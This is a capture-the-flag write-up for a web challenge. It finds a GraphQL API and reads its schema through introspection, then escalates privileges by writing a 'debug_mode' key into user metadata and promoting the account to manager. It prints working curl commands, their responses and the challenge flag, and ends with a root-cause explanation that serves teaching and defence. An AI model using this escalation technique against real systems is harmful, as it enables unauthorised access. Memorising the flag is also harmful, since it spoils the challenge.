# Aetherion Dynamics

*Challenge prompt: [question.md](question.md) - [screenshot](question.jpg)*


**Category:** web
**Challenge:** Aetherion Dynamics - Infrastructure Beyond Limits
**Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`

## Finding the API

The landing page is static and the `Server` header says Werkzeug (Flask). I
fuzzed the obvious paths and they all 404'd except `/graphql`:

```bash
for p in api login admin docs graphql; do
  echo -n "$p -> "; curl -s -o /dev/null -w '%{http_code}\n' http://34.14.161.157:8083/$p
done
```

A quick typename ping confirmed it:

```bash
curl -s http://34.14.161.157:8083/graphql \
  -H 'Content-Type: application/json' --data '{"query":"{ __typename }"}'
# {"data":{"__typename":"Query"}}
```

## Reading the schema

Introspection was left on, so I pulled the query/mutation names. The ones that
mattered:

- `companySecret` - the flag, managers only
- `updateMetadata(metadataJson: String!)`
- `promoteToManager`

`{ me }` showed I was `guest_employee | Role: EMPLOYEE`, and asking for
`companySecret` directly gave `Access Denied: Managers Only.` So I needed to
become a manager.

## The privesc

`promoteToManager` didn't just reject employees - the error was oddly specific:

```
Unauthorized: You must be a Manager or in Debug Mode.
```

"or in Debug Mode" is the whole bug. And `updateMetadata` happily let me write a
`debug_mode` key into my *own* metadata:

```bash
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  --data '{"query":"mutation { updateMetadata(metadataJson: \"{\\\"debug_mode\\\":true}\") { ok } }"}'
# {"data":{"updateMetadata":{"ok":true}}}
```

With debug mode on, the promotion went through:

```bash
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  --data '{"query":"mutation { promoteToManager { newRole } }"}'
# {"data":{"promoteToManager":{"newRole":"MANAGER"}}}
```

Now `{ me }` reported `Role: MANAGER`, and the secret opened up:

```bash
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  --data '{"query":"{ companySecret }"}'
# {"data":{"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"}}
```

The four steps in order are in [`solve.sh`](solve.sh).

## Root cause

The promote resolver treated a user-editable metadata field (`debug_mode`) as an
auth signal. Debug behaviour should come from server config, never from data the
user can write. The flag name says the rest.
